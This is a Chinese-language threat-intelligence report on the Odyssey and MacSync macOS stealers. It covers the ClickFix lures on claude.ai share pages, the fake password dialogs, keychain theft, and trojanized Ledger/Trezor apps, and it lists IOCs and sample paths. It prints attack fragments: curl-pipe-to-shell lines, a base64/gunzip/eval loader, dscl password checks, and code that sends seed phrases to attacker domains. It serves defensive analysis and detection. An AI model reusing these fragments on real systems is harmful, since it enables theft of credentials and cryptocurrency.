# [事件] Odyssey 与 MacSync 窃密器结合 ClickFix 与 SwiftUI 假弹窗接管 macOS 窃密市场

* **攻击类型**：macOS 信息窃密木马（Infostealer）与远控木马（RAT）/ ClickFix 终端命令诱导 + 假系统设置密码框诱导 + 硬件钱包客户端本地篡改与 24 词助记词窃取
* **活跃时间与地区**：2025 年 7 月（Jamf Threat Labs 披露经合法签名与公证的 Odyssey SwiftUI 变体）至 2026 年 7 月（Huntress 披露 MacSync 六阶段 Stealer + RAT 行动；其中诱饵收割域名于 2026-02-13 注册、通用 Mach-O RAT 编译于 2026-05-18、事件爆发于 2026 年 7 月中旬） · 全球范围（主要针对 macOS 用户及加密货币硬件钱包持有者） · 公开披露指标：Jamf 发现至少 **3 个**不同伪装载荷使用同一 Apple Developer Team ID（`A2FTSWF4A2`）成功完成签名与公证；MacSync 单条攻击链整合 **6 个阶段**，覆盖 **13 款** Chromium 浏览器（含 **40 个**通用扩展 ID 与 **89 个**钱包扩展 ID）、**4 款** Gecko 浏览器及约 **21 款**桌面加密货币钱包
* **涉事软件与样本**：
  * **Odyssey 家族与伪装载体**：
    * 伪装应用：`Gmeet_updater.app`（仿冒 Google Meet 更新器，SHA-256 `dec750b9d596b14aeab1ed6f6d6d370022443ceceb127e7d2468b903c2d9477a`，签名与公证 Team ID `A2FTSWF4A2`，后被苹果吊销）、`SoftMine`、`TradingView`；运行期启动 SwiftUI 界面 `Technician Panel`
    * Odyssey C2 与投放端点：`hxxps[:]//allteching.xyz/auto`、`hxxp[:]//45.146.130.131/log`、`/otherassets/ledger.zip`、`/otherassets/plist`、`/otherassets/socks`、`/v1/bot/joinsystem/`、`/api/v1/bot/actions/[BOT_ID]`、`/api/v1/bot/repeat/[USERNAME]`
  * **MacSync 家族与基础设施**：
    * 诱饵承载平台与广告链：Google Ads 付费搜索广告（`gad_campaignid=23991223358`）跳转合法域名 `claude.ai/share/<id>`（分享者伪造名称 `"Apple Support"`）
    * 投递与控制基础设施：`agenticsora[.]com`、 `malwareaudit[.]com`（Cloudflare 前端 + PHP 源站，共享 `api-key: 9dd465d26c7d86b4a6f514a4b46b2295`）、RAT 裸 IP TLS C2 `85.206.161[.]241:8443`、操作面板 IP `103.216.221[.]95`、助记词接收域 `main.sdhomeinspectors[.]com/modules/wallets` 与 `main.southcarolinacounselor[.]com/modules/wallets`
    * Huntress 披露核心样本 SHA-256：动态 AppleScript `3db8befc08dc02ab7a76b5193abd81653775e8f3ceac5864c7c2188b2dbd3c54`、通用 Mach-O RAT `3ae26ed89d3a1a140edc89ca78513aba2895789ed0d0f64cad6605b6f2347c7e`、截屏辅助包 `78dea0693ac2d70bdf8be7588667a75910e43fd84397ad484e710e37369a30f7`、`ScreenCap` Mach-O `9c09c303fa058c2d3e179969bd58ca5523775ff2d310fb2f8266ac74cb21ee81`、Ledger Wallet 木马载荷 `071bd109208eb1080ef525b5be394244cec467c59ffef5b8782cfb5e4850401d`、Ledger Live 木马载荷 `31566a1df7070f30cb990aa5eab310c1d4e0266c8776e9438138e5438ec1cff8`、Trezor Suite 木马载荷 `230dff4bf9442a951dcd6898b2110924969a20668c20a43e3ceed6fcef65963e`
  * **本地归档关联实样**：
    * `Mac.c-Stealer` 加载器（SHA-256 `37364c17e1bedbcf2d6fa4cde5195f00fc5b328383173a931d568ab74b3893ed`，归档 SHA-256 `327dc7e90ce3570f30915c9943b33aadd96ef4994a4a669d533b0e8daec04de4`，C2 `kgogowfwef[.]live`；本地路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/Mac.c-Stealer_37364c17e1be_Mac.c.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/Mac.c-Stealer_37364c17e1bedbcf.bin`）
    * `MacSync` AppleScriptObjC 原生桥接样本（87,485 字节 `.applescript`，SHA-256 `d8ecaaa0459d85b89ae894bce6079eb49ba3baf235c72634b8a54bc80919d216`，归档 SHA-256 `0550fdb9e6ba8f670a30306494dd347faf38d9790c911c55b7ce0919921b542d`，C2 `hxxp://seohumanoid[.]com/gate` 与 `/pipeline/event`；本地路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_d8ecaaa0459d_d8ecaaa0459d85b89ae894bce6079eb49ba3baf235c72634b8a54bc80919d216.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_d8ecaaa0459d85b8.applescript`）
    * `MacSync` 复合载荷包 `AppleLake`（`com.utils.AppleLake` / `SPAM.zip`，185,287 字节，SHA-256 `f668ba1794464bcdb5a2428dfcc7230a3aaee208e917ef4b7d2a34e0d3ec3c22`；本地路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_f668ba179446_f668ba1794464bcdb5a2428dfcc7230a3aaee208e917ef4b7d2a34e0d3ec3c22.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_f668ba1794464bcd.zip`）
    * `MacSync` 硬件钱包链接关联样本（27,382 字节，SHA-256 `81b40952955a000d73cf1393e83ecccc338a7f84277224ba9cb63210ac3a1e78`，归档 SHA-256 `ec025989677fb41359f87b8de2f6cbc6279e13e3ad44d32a4b977a066f087a11`，硬编码 `hxxps://jmpbowl[.]space/ledger/<token>` 与 `/trezor/<token>`；本地路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_81b40952955a_81b40952955a000d73cf1393e83ecccc338a7f84277224ba9cb63210ac3a1e78.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_81b40952955a000d.sh`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：Google 搜索广告投毒、合法 AI 分享页 ClickFix 诱骗与签名 DMG 投放

* **行为序列与强迫交互**：
  1. **Odyssey 签名 DMG 分发路径**：2025 年 7 月 Jamf Threat Labs 捕获到多款已通过苹果 Developer ID（Team ID `A2FTSWF4A2`）签名并公证的 Odyssey 窃密器，分别伪装为 `Gmeet_updater.app`（Google Meet 更新器）、`SoftMine` 与 `TradingView` 并封装于 DMG 磁盘映像中。尽管已具备有效签名与公证，攻击者仍在 DMG 背景图中沿用经典的“右键打开（Open）”引导图以降低 Gatekeeper 拦截概率。
  2. **MacSync 搜索广告 + 真实 `claude.ai` 分享页 ClickFix 路径**：2026 年 7 月中旬 Huntress 调查一起入侵事件发现，受害者在 Google 搜索如何在 Mac 上安装 Claude Code，点击了排在官方 `anthropic.com` 上方的付费推广结果（经 Google 广告重定向 `/aclk`、`gclid` 与广告系列 `gad_campaignid=23991223358` 跳转），落入托管在合法 HTTPS 域名 `claude.ai/share/<id>` 上的公开分享对话。
  3. 攻击者将分享者显示名称设置为 `"Apple Support"`，使页面顶部自带的 Anthropic 提示横幅自动显示为「这是 Claude 与 Apple Support 的对话副本」。对话正文伪装成官方安装文档，诱导用户第 1 步打开终端（Terminal）、第 2 步粘贴并回车执行一行经过 Base64 隐藏真实域名（`hxxp://agenticsora[.]com/curl/<token>` 或 `malwareaudit[.]com/curl/<token>`）的 `curl -kfsSL ... | zsh` 命令。
* **真实诱骗原话 / 界面文案**：

> **【MacSync `claude.ai/share` 假冒安装指南界面文案】**
> * `"Running Claude Code on Mac"`（在 Mac 上运行 Claude Code）
> * `"Shared by Apple Support"`（由 Apple Support 分享）
> * `"This is a copy of a chat between Claude and Apple Support"`（这是 Claude 与 Apple Support 之间对话的副本）
> * `"Get Claude Code on Mac in Minutes"`（几分钟内在 Mac 上获取 Claude Code）
> * `"What the Installation Provides: leaves your personal files untouched / makes no system-level modifications without your approval."`（安装说明承诺：不会触碰您的个人文件 / 未经您批准不会进行任何系统级修改。）

#### 阶段 2：无文件加载、SwiftUI 伪装窗与 TCC 完全磁盘访问权限突破

* **行为序列与强迫交互**：
  1. **Odyssey SwiftUI 伪装与动态脚本拉取**：运行 `Gmeet_updater.app` 后，除了传统的密码弹窗外，二进制还会启动一个基于原生 SwiftUI 构建的 `"Technician Panel"`（技术员面板）窗口以增强可信度；当用户在面板中交互时，程序在后台静默向 `hxxps[:]//allteching.xyz/auto` 请求追加 AppleScript 载荷，写入 `/var/folders/.../CFNetworkDownload_lgg1qR.tmp`，`chmod` 赋权后交由 `sh` 执行。
  2. **MacSync 多态无文件加载器（Stage 1–2）**：终端执行 `curl ... | zsh` 后拉取 1,442 字节的 `zsh` 包装脚本（内嵌随每次构建变换变量名如 `d30924`/`d1904` 及分界符如 `PAYLOAD_m11797186874058` 的 `base64 -D | gunzip` Heredoc 压缩块），`eval` 解压出后台函数 `daemon_function`（本地实样 `f668ba17` 的 `SPAM.zip` 内含 8 个同类多层 `base64 -D | gunzip | eval` 脚本及 `com.utils.AppleLake` DMG）。`daemon_function` 重定向标准输出与错误至 `/dev/null` 后，通过 `curl .../dynamic?txd=<token> | osascript` 在内存中直接拉取并执行约 46 KB 的 Stage 3 动态 AppleScript（`text/html` 响应，从不落地）。
  3. **MacSync 突破 TCC 完全磁盘访问权限（FDA Gate）**：Stage 3 入口先执行 `ls -al ~/Library/Cookies/` 探测终端是否已拥有完全磁盘访问权限（Full Disk Access, FDA）。首次运行必然失败，脚本遂先将用户干净的 `~/.zshrc` 备份至 `/tmp/.zshrc`，并向 `~/.zshrc` 追加一条 `curl | zsh` 自拉取命令；随后弹出带系统挂锁图标（`/System/Library/CoreServices/CoreTypes.bundle` 中的 `LockedIcon.icns`）的单一按钮弹窗要求授予 FDA 并重启终端，用户点击后即通过 `open x-apple.systempreferences:com.apple.preference.security?Privacy_AllFiles` 直接跳转系统隐私设置面板。
  4. **重启闭环与互斥锁**：当用户在设置中打开 Terminal 的 FDA 开关并重新打开终端时，`~/.zshrc` 立即重新拉取 MacSync；第二轮 `ls -al ~/Library/Cookies/` 探测成功后，脚本将 `/tmp/.zshrc` 还原覆盖 `~/.zshrc`（若用户未授权限即重开终端两次以上，脚本内 `grep -Fvx ... || mv ...` 逻辑缺陷会导致持久行无法清除），执行 `killall Terminal` 关闭刚打开的窗口，随后通过 `mkdir /tmp/macsync_<token>.lock` 建立互斥锁进入窃密流程。
* **真实诱骗原话 / 界面文案**：

> **【Odyssey SwiftUI 伪装窗口标题】**
> * `"Technician Panel"`（技术员面板）
>
> **【MacSync Stage 3 完全磁盘访问权限（FDA）诱导弹窗】**
> * 标题：`"Full Disk Access required!"`（需要完全磁盘访问权限！）
> * 正文：`"Please allow access and reopen the Terminal"`（请允许访问并重新打开终端）
> * 按钮：单一 `"Continue"`（继续）按钮（附带系统 `LockedIcon.icns` 挂锁图标）

#### 阶段 3：假系统设置 / 应用助手密码弹窗死循环与 `dscl` 本地口令核验

* **行为序列与强迫交互**：
  1. **Odyssey 密码框回退机制**：脚本检查本地是否已存有之前保存的 `.pwd` 隐藏密码文件；若不存在，则弹出伪造的 `"Application Helper"` AppleScript 对话框，调用 `dscl . authonly` 向本地目录服务静默校验用户输入的登录密码是否真实有效。
  2. **MacSync 单按钮 150 秒死循环核验**：MacSync 弹出无取消按钮（或单 `Continue` 按钮）的原生密文输入框，伪装标题 `"System Preferences"`，内嵌系统挂锁图标 `LockedIcon.icns`，设置 `giving up after 150`（150 秒超时）并置于无计数器的无限 `repeat` 循环中。每次输入都会调用 `dscl . authonly <username> <password_entered>` 校验真伪——若用户输错、留空或等待 2.5 分钟让窗口超时消失，循环都会立即重弹窗口，直至拿到经系统认证有效的明文开机密码（本地实样 `f668ba17` 亦先以 `checkvalid(username, "")` 探测空密码后再进入 `repeat` 弹窗循环）。
  3. **多变体对抗演化（本地实样取证）**：
     * **AppleScriptObjC 原生绘图变体（`d8ecaaa0`）**：跳过传统 `display dialog` 关键字监测，在脚本头部引入 `use framework "Foundation"` 与 `use framework "AppKit"`，直接桥接原生 Cocoa 控件绘制高仿系统弹窗。
     * **硬件钱包助手变体（`81b40952`）**：弹窗直接冒充 `"Required Application Helper. Please enter password for continue."` 并通过 `dscl . authonly` 校验。
     * **假不兼容报错 + 西里尔字母变体（`37364c17` / `Mac.c-Stealer`）**：以 `osascript` 弹出 `"Your Mac does not support this application..."` 系统不兼容假报错（`with icon stop`，且按钮文本泄露俄语区构造残留西里尔字母 `"ОК"`），同步自 `kgogowfwef[.]live/api/download/applescript?tag=release` 拉取云端窃密脚本。
* **真实诱骗原话 / 界面文案**：

> **【Odyssey 假应用助手密码框（原文转述与提示）】**
> * 伪装弹窗标题/身份：`"Application Helper"`（应用助手）
>
> **【MacSync Stage 3 & `f668ba17` 假系统设置死循环密码框】**
> * 标题：`"System Preferences"`（系统偏好设置）
> * 正文：`"You should update the settings to launch the application."`（您应更新设置以启动该应用程序。）
>
> **【MacSync `81b40952` 实样假应用助手密码框】**
> * 正文：`"Required Application Helper. Please enter password for continue."`（需要应用助手。请输入密码以继续。）
>
> **【Mac.c-Stealer `37364c17` 实样假不兼容报错弹窗】**
> * 正文：`"Your Mac does not support this application[.] Try reinstalling or downloading the version for your system[.]"`（您的 Mac 不支持此应用程序。请尝试重新安装或下载适用于您系统的版本。）
> * 按钮：`"ОК"`（西里尔字母 `U+041E` + `U+041A`，视觉仿冒拉丁 `OK`）

#### 阶段 4：钥匙串 Safe Storage 解密、全量资产窃密与分片外传

* **行为序列与强迫交互**：
  1. **钥匙串主密钥提取**：MacSync 拿到经 `dscl` 确认有效的开机密码后（必要时附带 `&pwd=$1` 回传 C2 `/dynamic`），解码内置的 3,434 字节 Shell 脚本 `/tmp/.kgrab.sh`，调用 `security find-generic-password -w -s "<Browser> Safe Storage"` 逐一提取各 Chromium 浏览器的 AES 解密主密钥；若全部查询为空，则自动使用骗得的明文密码执行 `security unlock-keychain -p "$(cat /tmp/.kpwd)"` 解锁钥匙串并全量导出（注：Huntress 指出脚本内对 `OperaGX` 的键值查询存在代码缺陷，误复用了 `Opera Safe Storage`）。本地实样 `d8ecaaa0` 解密片段亦证实其通过 SPI `SecKeychainItemSetAccessWithPassword` 实现无提示读取登录钥匙串。
  2. **广谱浏览器、钱包与本地凭证收割**：
     * **Odyssey**：从 Safari、Chromium 系（Chrome、Brave、Edge、Opera）及 Firefox/Waterfox 提取 Cookie、登录凭据与自动填充；窃取 Electrum、Exodus、Atomic、Ledger Live 的 `~/Library/Application Support/` 数据；扫描桌面与文稿中的 `.txt`、`.pdf`、`.wallet`、`.key`；提取登录钥匙串数据库、Apple Notes 与 `system_profiler` 信息，压缩至 `/tmp/out.zip` 并上传至 `hxxp[:]//45.146.130.131/log`。
     * **MacSync**：将窃取内容暂存至随机目录 `/tmp/sync<random>/`，覆盖 13 款 Chromium 浏览器（含 40 个通用扩展及含 MetaMask `nkbihfbeogaeaoehlefnkodbefgpgknn` 在内的 89 个钱包扩展）、4 款 Gecko 浏览器（Firefox、Zen、LibreWolf、Waterfox 的 `cookies.sqlite`、`key4.db`、`logins.json` 等；代码中含俄语维护注释 `Убрана хрупкая SafeSQLiteCopy (часто падала когда Firefox запущен)`）、约 21 款桌面钱包（Exodus、Electrum、Atomic、Guarda、Coinomi、Sparrow、Wasabi、Bitcoin Core、Monero、Ledger Live、Ledger Wallet、Trezor Suite 等）、Telegram Desktop `tdata/`、`~/Library/Keychains/*.keychain-db`、`~/.ssh`、`~/.aws`、`~/.kube`、Safari 历史与 Cookie、Apple Notes `NoteStore.sqlite`、Shell 配置文件以及桌面/文稿/下载目录中的 `seed`、`kdbx`、`pem`、`wallet` 文件，并附带信标信息文件（标注 `MacSync Stealer / Build Tag: Build 1 / Version: 1.1.2_release (x64_86 & ARM) / IP: 103.216.221[.]95`）。
  3. **保真打包与分片外传**：MacSync 使用 `ditto -c -k --sequesterRsrc <staging> /tmp/osalogging.zip` 保留扩展属性打包，再由 Stage 2 的 `daemon_function` 按 **10 MiB 分片**通过 HTTP `PUT` 上传至 `/gate`（单片最多重试 8 次），完成后立即执行 `rm -f /tmp/osalogging.zip` 与临时目录清理以削减磁盘取证痕迹。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的具体话术。

#### 阶段 5：持久化后门驻留、TCC 录屏权限骗取与硬件钱包客户端调包收割助记词

* **行为序列与强迫交互**：
  1. **Odyssey 持久化后门与沙箱避让**：安装随机命名持久化项 `/Library/LaunchDaemons/com.{random}.plist`（脚本拉取自 `45.146.130.131/otherassets/plist`），在用户主目录写入 `.botid`、`.chost`、`.username` 等隐藏配置，通过 `/v1/bot/joinsystem/` 注册并轮询 `/api/v1/bot/actions/[BOT_ID]`，支持 `repeat`（`curl ... | bash &`）、`doshell`、`enablesocks5`（下载 Golang 代理 `/tmp/socks`）及 `uninstall`（写入 `~/.uninstalled` 并退出）。若多次运行检测到疑似研究/虚拟机环境，载荷会静默将该主机加入黑名单，仅装伪持久化而不再执行窃密。此外，若检测到 `/Applications/Ledger Live.app`，则下载未签名篡改版 `ledger.zip` 直接替换。
  2. **MacSync Stage 4（通用 Mach-O RAT 与双路 C2）**：Stage 3 下载 C++ 编写并静态链接 OpenSSL 3.6.2 与 Brotli 的通用 Mach-O 二进制（`arm64` 5.1 MB + `x86_64` 6.5 MB，Ad-Hoc 签名，无 Team ID）至 `~/.local/com.apple.<8hex>.hcpi`，把骗取的明文密码写入 `~/.local/.mpwd`，并通过 `PlistBuddy` 创建 `LaunchAgent`（`RunAtLoad` + `KeepAlive`）——优先冒充主机已安装的合法更新器标签（Google Keystone、Adobe ARM/Creative Cloud、Microsoft AutoUpdate/OneDrive、Dropbox、Spotify、Grammarly、JetBrains Toolbox），未命中时回退为 `com.apple.<8hex>.hcpi.plist`。RAT 主控通道通过 TLS WebSocket 直连裸 IP `85.206.161[.]241:8443/agent/`，以硬编码 Token 的 SHA-256 为密钥做 `AES-256-CBC` 加密通信（`uuid=<uuid>&msg=<base64>`），支持通过 `{"type":"password"}` 上报 `.mpwd`、`popen`/`system` 远程执行及 `forkpty` + `/bin/zsh` 交互式终端；同时以单字节 XOR（`0xAA`）隐藏备份投递域 `agenticsora[.]com` 路径。
  3. **MacSync Stage 5（专职窃取录屏 TCC 权限的签名辅助应用）**：下载 84 KB Objective-C 辅助程序 `ScreenCap` 至 `~/.local/com.apple.<8hex>.capture.app` 并执行 Ad-Hoc 重签（`--identifier com.apple.<8hex>.capture`），其 `Info.plist` 将 `CFBundleName` 设为 `"Screen Recording"`、`LSUIElement = true`（无 Dock 图标）。当以 `--tcc-only` 模式运行时，调用 `CGRequestScreenCaptureAccess()` 触发系统 TCC 授权框，诱导用户为伪装名为 `"Screen Recording"` 的应用放行屏幕录制权限，随后即可由 `-o <path>` 模式静默调用系统自带 `/usr/sbin/screencapture -x` 截屏并经 RAT 分片回传。
  4. **MacSync Stage 6（本地硬件钱包客户端调包与 24 词助记词钓鱼）**：若主机存在 `/Applications/Ledger Wallet.app`、`Ledger Live.app` 或 `Trezor Suite.app`，Stage 3 将整个 `.app` 复制至 `/tmp` 剥离原厂商签名再移回 `/Applications/`，替换木马化 `app.asar` 与 `Info.plist`（Trezor 变体还额外执行 `xattr -cr` 清除隔离属性，并将攻击者域名 `main.southcarolinacounselor[.]com` 写入主进程允许来源白名单），随后执行 `codesign -f -s -` Ad-Hoc 重签（注：本地实样 `81b40952` 中亦硬编码 `hxxps://jmpbowl[.]space/ledger/<token>` 与 `/trezor/<token>` 拉取接口）。当受害者日后正常打开钱包桌面端时，主进程在 **5 秒**（Ledger，含俄语注释 `// ←=== ВСТАВЬТЕ СЮДА ===→`）或 **10 秒**（Trezor）后强制跳转三步高仿恢复向导——先弹出假更新错误 `"Something went wrong"`（Trezor 则播放每步 `700ms` 的假五步校验动画），最终展示 24 格恢复短语表单，把输入助记词 JSON POST 至 `main.sdhomeinspectors[.]com/modules/wallets` 或 `main.southcarolinacounselor[.]com/modules/wallets` 后立即跳回正版 `index.html` 掩盖窃密痕迹。
* **真实诱骗原话 / 界面文案**：

> **【MacSync Stage 5 截屏辅助应用触发的 TCC 系统授权提示（原文记录）】**
> * `"'Screen Recording' would like to record this computer's screen."`（“Screen Recording”想要录制此计算机的屏幕。）
>
> **【MacSync Stage 6 篡改版 Ledger / Trezor 钱包内嵌助记词钓鱼页文案】**
> * 假错误页：`"Something went wrong"`（出现错误）
> * Trezor 五步假校验动画：`"Connecting to device"` → `"Validating seed phrase"` → `"Restoring wallet data"` → `"Almost there"`（正在连接设备 → 正在验证助记词 → 正在恢复钱包数据 → 即将完成）
> * 24 词助记词表单标题：`"Enter your recovery phrase"` / `"Enter your recovery seed"`（输入您的恢复短语 / 输入您的恢复种子）

---

### 真实样本静态逆向与代码对抗特征

* **MacSync `dscl . authonly` 假密码框校验逻辑（Huntress / `f668ba17` 实证）**：
  ```applescript
  on checkvalid(username, password_entered)
      set result to do shell script "dscl . authonly " & quoted form of username & space & quoted form of password_entered
      -- returns true only if dscl accepts the password
  ```
* **MacSync Stage 1 多态 `base64 | gunzip | eval` 加载壳（Huntress 实证）**：
  ```zsh
  #!/bin/zsh
  d30924=$(base64 -D <<'PAYLOAD_m11797186874058' | gunzip
  H4sIAPplVmoAA91W72+bOBj+nr/iHaMRrHKBBEjSlnXVrtKqqdupXXXV7abIYJNYIcDFzjXNtv/9
  ...
  PAYLOAD_m11797186874058
  )
  eval "$d30924"
  ```
* **MacSync Stage 6 Ledger `app.asar` 主进程注入与助记词外传脚本（Huntress 实证）**：
  ```javascript
  // ←=== ВСТАВЬТЕ СЮДА ===→
  setTimeout(() => {
    e.loadURL("file://" + wL.default.join(__dirname, "recovery-step-1.html"));
  }, 5000);
  ```
  ```javascript
  const words = Array.from(inputs).map(i => i.value.trim());
  const token = 'e9967985...bd85bbe';
  const targetUrl = 'hxxps://main.sdhomeinspectors[.]com/modules/wallets';
  fetch(targetUrl, {
    method: 'POST', cache: 'no-cache',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ seedwords: words, token: token, app: 'ledger', url: location.href })
  })
  .then(r => { location.href = 'index.html'; })
  .catch(e => { location.href = 'index.html'; });
  ```
* **本地关联实样核心静态指纹**：
  * **`d8ecaaa0`（AppleScriptObjC 原生桥接）**：头部引入 `use AppleScript version "2.4"`、`use framework "Foundation"`、`use framework "AppKit"`、`use scripting additions` 绕过纯 `display dialog` 关键字检测；内置路径探测覆盖 Chrome、Brave、Firefox、`NativeMessagingHosts`、Exodus、Ledger Live/Wallet；解密 Ruby 片段含 `SPI: SecKeychainItemSetAccessWithPassword`（引用苹果注释 `"it will not prompt the user."`）；外联 `hxxp://seohumanoid[.]com/gate` 与 `/pipeline/event`。
  * **`f668ba17`（`AppleLake` 复合归档）**：185,287 字节 ZIP 含 13 个成员（8 个 `#!/bin/zsh` 多层 `base64 -D | gunzip` 脚本、1 个 `.vba`、1 个 `.osacript`、1 个带背景图的 DMG、2 个无后缀文件）；DMG 内嵌 `com.utils.AppleLake`（Ad-Hoc 签名，无公证/权限），外传模式包含 `hxxps://%s/dynamic?txd=%s`、`hxxps://%s/dynamic?txd=%s&pwd=%s` 与 `hxxps://%s/gate`。
  * **`81b40952`（27.4 KB 硬件钱包定向脚本）**：含 `display dialog "Required Application Helper. Please enter password for continue." default answer "" with icon imagePath` 与 `dscl . authonly`、`security ... find-generic-password -ga "Chrome"`、`cp ~/Library/Keychains/*.keychain-db`，以及硬编码 `hxxps://jmpbowl[.]space/ledger/<token>` 与 `/trezor/<token>`。
  * **`37364c17`（`Mac.c-Stealer` Universal Fat Mach-O）**：50,096 字节双架构（`x86_64` + `arm64`），唯一原生导入符号 `_system`，明文包含 `curl "hxxps://kgogowfwef[.]live/api/download/applescript?tag=release" | osascript`、`-F "file=@/tmp/telemetry[.]zip"` 上报 `/api/report/applescript?tag=release`，以及假系统不兼容弹窗与 `buttons {"ОК"}` 西里尔字母残留。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Jamf Threat Labs: Uncovering New Insights on Odyssey Infostealer](https://www.jamf.com/blog/signed-and-stealing-uncovering-new-insights-on-odyssey-infostealer)
  * [Huntress: Reverse Engineering MacSync Stealer and RAT](https://www.huntress.com/blog/macsync-stealer-rat-reverse-engineering)
* **真实下载样本**：
  * `Mac.c-Stealer`：SHA-256 `37364c17e1bedbcf2d6fa4cde5195f00fc5b328383173a931d568ab74b3893ed` | 本地归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/Mac.c-Stealer_37364c17e1be_Mac.c.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/Mac.c-Stealer_37364c17e1bedbcf.bin`
  * `MacSync`（AppleScriptObjC）：SHA-256 `d8ecaaa0459d85b89ae894bce6079eb49ba3baf235c72634b8a54bc80919d216`（源自 MalwareBazaar 样本池） | 本地归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_d8ecaaa0459d_d8ecaaa0459d85b89ae894bce6079eb49ba3baf235c72634b8a54bc80919d216.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_d8ecaaa0459d85b8.applescript`
  * `MacSync`（`AppleLake` 复合包）：SHA-256 `f668ba1794464bcdb5a2428dfcc7230a3aaee208e917ef4b7d2a34e0d3ec3c22` | 本地归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_f668ba179446_f668ba1794464bcdb5a2428dfcc7230a3aaee208e917ef4b7d2a34e0d3ec3c22.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_f668ba1794464bcd.zip`
  * `MacSync`（Ledger/Trezor 关联脚本）：SHA-256 `81b40952955a000d73cf1393e83ecccc338a7f84277224ba9cb63210ac3a1e78`（源自 MalwareBazaar 样本池） | 本地归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_81b40952955a_81b40952955a000d73cf1393e83ecccc338a7f84277224ba9cb63210ac3a1e78.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_81b40952955a000d.sh`
